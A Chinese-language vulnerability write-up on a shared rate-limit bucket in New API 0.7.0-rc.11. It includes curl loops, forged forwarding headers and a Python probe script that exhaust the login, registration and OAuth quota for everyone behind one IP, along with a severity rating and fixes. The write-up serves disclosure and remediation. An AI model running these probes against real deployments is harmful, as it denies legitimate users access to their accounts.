# New API 0.7.0-rc.11：CriticalRateLimit「CT」共享桶跨 15 条认证端点耗尽

## 一句话结论

`CriticalRateLimit` 的分桶键是 `key := mark + c.ClientIP()` —— **唯一维度是来源 IP**，没有用户名 / 账号 / 会话维度；额度 `20 发 / 1200s`；而同一个 `"CT"` mark 被 **15 条安全敏感端点共享**（login / register / reset_password / user/reset / verification / 8 条 oauth 回调 / oauth/state / login-verify）。

于是任意匿名者只要对一个**完全匿名、无参数、无副作用**的端点（`GET /api/oauth/state`）连发 20 次，就把自己这个来源 IP 的 CT 配额打满 —— 同一 NAT / 办公网出口下所有用户在约 20 分钟内无法登录、注册、改密、找回密码、走任何 OAuth。**20 发即触发，不需要任何凭据。**

## 指纹识别（先确认是不是这一型）

```bash
curl -sS --noproxy '*' http://<IP>:<PORT>/api/status
# 关键字段：version / system_name / server_address / turnstile_check / register_enabled
# 响应头：X-New-Api-Version: <version>
```

判型要点：

| 现象 | 型别 |
|---|---|
| 打满后**加伪造 X-Forwarded-For 立刻 200** | XFF 绕过型（gin 未 SetTrustedProxies，见 kb#606）——**不是本条** |
| 打满后换 XFF / X-Real-IP / CF-Connecting-IP / Forwarded / 多值 XFF **全部仍 429** | 本条（键=真实来源 IP，绕不掉） |
| 429 是空体 `Content-Length: 0` 且带 `Retry-After` | 应用层 CriticalRateLimit（可以按本条判） |
| 429 是 nginx/CDN HTML 错误页 | 网关层，与本条无关 |

## 前置条件

- 目标为 New API / one-api 系，`/api/status` 可匿名读出版本（0.7.0-rc.11 实测；0.4.0 起各代际同构，端点集合与阈值需按版本核对）。
- **必须 `curl --noproxy '*'` 直连源站口**（或 `http.client` / `requests(trust_env=False)`）。走代理会改写出口 IP，桶与别人的混在一起，RA 序列必然断裂 —— 这是最常踩的假阴性。
- 无需凭据、无需注册、无需账号；`register_enabled=false` 也不影响（见下：限速在业务判断之前）。
- 串行间隔 ≥2.8s，记录每一发的 `status / Content-Length / Retry-After`。

## 复现步骤

### 0) 对照基线（确认 429 只落在 CT 中间件）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' http://<IP>:<PORT>/api/status    # 期望 200
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' http://<IP>:<PORT>/api/pricing   # 期望 401（受鉴权但不受 CT 限速）
```

`/api/status` **不消耗 CT 配额**，可作为全程的"我不在桶里"对照。

### 1) 量容量与窗口

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
T=http://<IP>:<PORT>

for i in $(seq 1 20); do
  U="zz_$(head -c5 /dev/urandom | xxd -p)"
  curl -sS -m 12 --noproxy '*' -A "$UA" -D /tmp/h.$i -o /tmp/b.$i \
    -w "cap$i %{http_code} %{size_download} " \
    -X POST $T/api/user/login -H 'Content-Type: application/json' \
    --data "{\"username\":\"$U\",\"password\":\"Zz!Probe9\"}"
  grep -i '^retry-after' /tmp/h.$i | tr -d '\r' || true
  sleep 2.8
done
```

实测（0.7.0-rc.11）：

```
cap01..cap19 → 200 / Content-Length: 88
               {"message":"Username or password is incorrect, or user has been banned","success":false}
cap20        → 429 / Content-Length: 0 / Retry-After: 1128
```

> **判据看 `200+业务 JSON` vs `429+0B`，不要抄死 88 这个字节数**（各代际业务文案长度不同）。

### 2) 证明桶键是「来源 IP」而不是用户名

桶满状态下逐发改单变量（每发间隔 3s）：

```
D1 全新假名              → 429 / RA=284
D2 username=root         → 429 / RA=281
D3 另一全新假名          → 429 / RA=277
D4 POST /api/user/register → 429 / RA=274
D7 又一新假名            → 429 / RA=265
D8 username=""（空串）   → 429 / RA=262
同刻 GET /api/status     → 200 / 3044B
同刻 GET /api/user/self  → 401 / 91B
```

全新假名与空串都不产生新桶、且与 `root` 共享同一条递减 RA 序列 ⇒ **桶键不含用户名**。`register_enabled=false` 的实例上 `POST /api/user/register` 仍先吃 429 —— 说明限速在业务判断之前，这 15 条端点的耗桶与业务可用性无关，是纯设计缺陷。

### 3) 跨端点共用同一桶（决定性判据）

桶满时逐发换单变量，全部 429，且 RA 落在**同一条单调递减序列**，相邻差恰好等于实际发送间隔：

```
K1  POST /api/user/login                    429 / RA=1078   ← 基线
K2  换 User-Agent                           429 / RA=1074
K3  随机 Cookie                             429 / RA=1071
K4  New-Api-User: 1                         429 / RA=1068
K5  X-Forwarded-For: 198.51.100.77          429 / RA=1065
K6  X-Real-IP: 203.0.113.88                 429 / RA=1062
K7  CF-Connecting-IP: 192.0.2.99            429 / RA=1059
K8  Forwarded: for=198.18.1.1               429 / RA=1055
K9  多值 X-Forwarded-For                    429 / RA=1052
K10 POST /api/user/register                 429 / RA=1049   ← 不同端点，同一桶
K11 POST /api/user/login/verify             429 / RA=1046   ← 不同端点，同一桶
K14 POST /api/oauth/state                   429 / RA=1036   ← 完全匿名端点，同一桶
K12 GET  /api/status                        200 / 3044B     ← 不受影响
K13 GET  /api/pricing                       401 / 91B       ← 不受影响
```

> **关键判读**：`Retry-After` 相邻差值 ≈ 实际发送间隔（3–4s），说明是**同一个计数器在走同一个窗口**，而不是多条独立限速各自计时。这是区分「共享桶」与「各自独立桶但恰好都满了」的唯一可靠方法。
>
> 转发头伪造一律无效（K5–K9 全 429）—— 与 kb#606 的 0.4.0 XFF 绕过型正好互补：那一型 `c.ClientIP()` 采信 XFF，这一型不采信。

### 4) 最小弹药：一条无参数、无副作用的匿名端点

源码 `router/api-router.go` 中 `GET /api/oauth/state` 走 `controller.GenerateOAuthCode`，**无需任何参数、无需登录、无副作用**，却同样挂 `CriticalRateLimit()` 的 `"CT"` 桶。本轮在桶满状态下用 `POST /api/oauth/state {"intent":"login"}` 与 register / login-verify 交错发送，三者 RA 落在同一序列（1049 → 1046 → 1036）。

⇒ 攻击者不需要任何有效用户名，也不需要制造任何"失败登录"噪音，20 发 `GET /api/oauth/state` 就能静默打满整桶。

### 5) 自动化探针（记录每发的 status / size / RA）

```python
#!/usr/bin/env python3
# probe_ct_bucket.py  <HOST> <PORT> [tls]
# 全程匿名、只读；只发 20 发容量探针 + 若干单变量，不刷量
import http.client, json, sys, time, random, string

HOST  = sys.argv[1]
PORT  = int(sys.argv[2])
TLS   = len(sys.argv) > 3 and sys.argv[3] == "tls"
SLEEP = 2.8
UA    = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def req(method, path, body=None, headers=None):
    cls = http.client.HTTPSConnection if TLS else http.client.HTTPConnection
    c = cls(HOST, PORT, timeout=15)
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        h["Content-Type"] = "application/json"
        data = json.dumps(body)
    c.request(method, path, body=data, headers=h)
    r = c.getresponse(); raw = r.read()
    out = (r.status, len(raw), r.getheader("Retry-After"), raw[:120])
    c.close()
    return out

def rndname():
    return "zz_" + "".join(random.choice(string.ascii_lowercase) for _ in range(10))

def show(tag, res):
    st, n, ra, head = res
    print(f"{tag:44s} {st:3d} / {n:5d}B / RA={ra}")
    time.sleep(SLEEP)
    return res

print("== step1: capacity (20 x login, unique fake names) ==")
cap = []
for i in range(1, 21):
    cap.append(show(f"cap{i:02d} login {rndname()}", req("POST", "/api/user/login",
                                                          {"username": rndname(), "password": "Zz!Probe9"})))
first429 = next((i for i, r in enumerate(cap, 1) if r[0] == 429), None)
print(f"--> first 429 at #{first429}; expected 20; RA at cap20 = {cap[-1][2]}")
if cap[-1][0] != 429:
    print("!! bucket not full -> stop (existing traffic may have consumed it, or threshold differs)")

print("== step2: bucket key = source IP? (fresh name / root / empty) ==")
for tag, nm in [("fresh-name", rndname()), ("root", "root"), ("empty", "")]:
    show(f"key/{tag}", req("POST", "/api/user/login", {"username": nm, "password": "Zz!Probe9"}))

print("== step3: cross-endpoint shared bucket? ==")
seq = [
    ("login",              "POST", "/api/user/login",          {"username": rndname(), "password": "Zz!Probe9"}),
    ("login + XFF",        "POST", "/api/user/login",          {"username": rndname(), "password": "Zz!Probe9"},
                                                                 {"X-Forwarded-For": "198.51.100.77"}),
    ("register",           "POST", "/api/user/register",       {"username": rndname(), "password": "Zz!Probe9", "email": "zz@example.invalid"}),
    ("login/verify",       "POST", "/api/user/login/verify",   {}),
    ("oauth/state GET",    "GET",  "/api/oauth/state",         None),
    ("status (control)",   "GET",  "/api/status",              None),
]
ras = []
for tag, m, p, b, *hdr in seq:
    r = show(f"x/{tag}", req(m, p, b, hdr[0] if hdr else None))
    if r[0] == 429 and r[2]:
        ras.append((tag, int(r[2])))
print("--> RA series:", ras)
print("    shared bucket iff: all 429 and RA strictly decreasing, delta == elapsed")
```

## 判据表

| 观察 | 结论 |
|---|---|
| 无转发头连发到第 N 发转 `429` 且 `Content-Length: 0` + `Retry-After` | 应用层 CriticalRateLimit 桶满 |
| **桶满后**全新假名 / `root` / 空串全部 429，RA 单调递减 | 桶键不含用户名（是来源维度） |
| 桶满后换 `X-Forwarded-For` / `X-Real-IP` / `CF-Connecting-IP` / `Forwarded` / 多值 XFF 仍 429 | `c.ClientIP()` 不采信客户端转发头，绕不掉 |
| **不同端点**的 429 RA 落在同一条单调序列（相邻差=发送间隔） | 15 条端点共用同一个 `"CT"` 桶（决定性） |
| 同刻 `/api/status` 200、`/api/pricing` 401 | 429 不来自网关/WAF，只来自 CT 中间件 |
| 一条匿名无副作用端点（`GET /api/oauth/state`）也能耗桶 | 存在零成本打满弹药，DoS 门槛 = 20 发 |

## 失败时的常见原因

1. **走了代理 / mitmproxy**：出口 IP 被改写，你打满的不是"自己这条"，RA 序列断裂、换用户名看起来像换桶。必须 `--noproxy '*'` 或 `trust_env=False`。
2. **429 其实来自 nginx/CDN/WAF**：有 HTML 错误页、`Server:` 头、非空体。看 `Content-Length: 0` + `Retry-After` 才判应用层。
3. **桶没满就测**：前序流量可能已消耗部分配额（这时第 10 几发就 429）。必须先量出"干净窗口第 20 发才转"，再谈桶键。
4. **误判成 XFF 绕过型**：加 XFF 变 200 的是 kb#606 那一型（0.4.0 默认部署未 `SetTrustedProxies`）；本条恰恰是 XFF 全无效。两者同一 middleware，但**相反的配置状态**，别混。
5. **阈值/端点集合随版本/分支变化**：20/1200s 是 0.7.0-rc.11 实测 + 源码值；别的 fork 见过 10/300s、5/60s。先实测容量，别抄。
6. **目标已修复**：每条端点独立 mark、或 `oauth/state` 移出 CT、或加入账号维度后，本条不再成立 —— 换用户名/端点会看到各自独立的 RA。

## 影响与定级（诚实边界）

**成立的部分**
- **可用性**：单来源 20 发匿名请求 → 该来源（同一 NAT / 办公网出口全体用户）约 20 分钟内无法登录、注册、改密、找回、OAuth。共享出口天然放大，无需任何凭据。
- **反自动化**：桶只有「来源 IP」一个维度，**无账号维度、无 account-lockout、无失败计数**，同一真实账号在每个 1200s 窗口内固定有 20 次免费口令验证机会；配合用户名存在性 oracle（如 bcrypt 时延差）构成持续口令验证通道。

**明确不主张**
- 未取得任何凭据、未取得任何会话、未读到任何他人数据 —— **不是身份接管**，不是访问控制绕过。
- 「多个真实独立出口把 20 发放大为 20×N」原理上成立（key 只含 IP），但本轮无法取得第二个真实出口，**该放大倍数未实测**。

**定级**：low（可用性 DoS + 限速设计缺陷；无数据泄露、无权限提升）。

## 修复

```go
// 1) 每个端点独立 mark，至少把「无副作用端点」与「口令校验端点」拆开
CriticalRateLimit("CT-login")     // login / login-verify
CriticalRateLimit("CT-register")  // register / verification / reset_password / user/reset
CriticalRateLimit("CT-oauth")     // oauth 回调 + oauth/state
// 2) 增加账号维度：key = mark + clientIP + normalize(username/email)，并配账号级 lockout
// 3) 对匿名且无副作用的端点用验证码 / PoW，而不是与登录共享配额
// 4) 若同时要防 XFF 伪造：SetTrustedProxies(真实反代网段) —— 只做这一条会把本条的 DoS 变成 kb#606 的无限口令验证
```

## 与相邻条目的关系（别搞混）

- **kb#606**（同 middleware、0.4.0 官方 tag）：`c.ClientIP()` 采信客户端 XFF → 每发换 XFF 换新桶 → **限速形同虚设，无限口令验证**（medium/high）。本条是**相反配置**下 XFF 无效，问题变成桶被打满 → **DoS**。两者共用同一份源码判据（`rate-limit.go` / `constants.go` / `api-router.go`），排查时先做「打满后加 XFF 是否 200」这一个二分。
- **kb#488**（Sub2API）：invalid_auth 限流 120/60s→封 60s，桶与 `/v1beta`、`/images` 共享，转发头不可重置 —— 同类「共享桶 + 转发头不可绕 + 匿名打满」的另一产品实例，可对照其判据写法。
- **kb#743**：New-API 系登录限速分桶两型的判型方法论（IP+XFF 型 / 用户名归一化型），本条是该二型之外的第三型：**IP 型 + 跨端点共享**。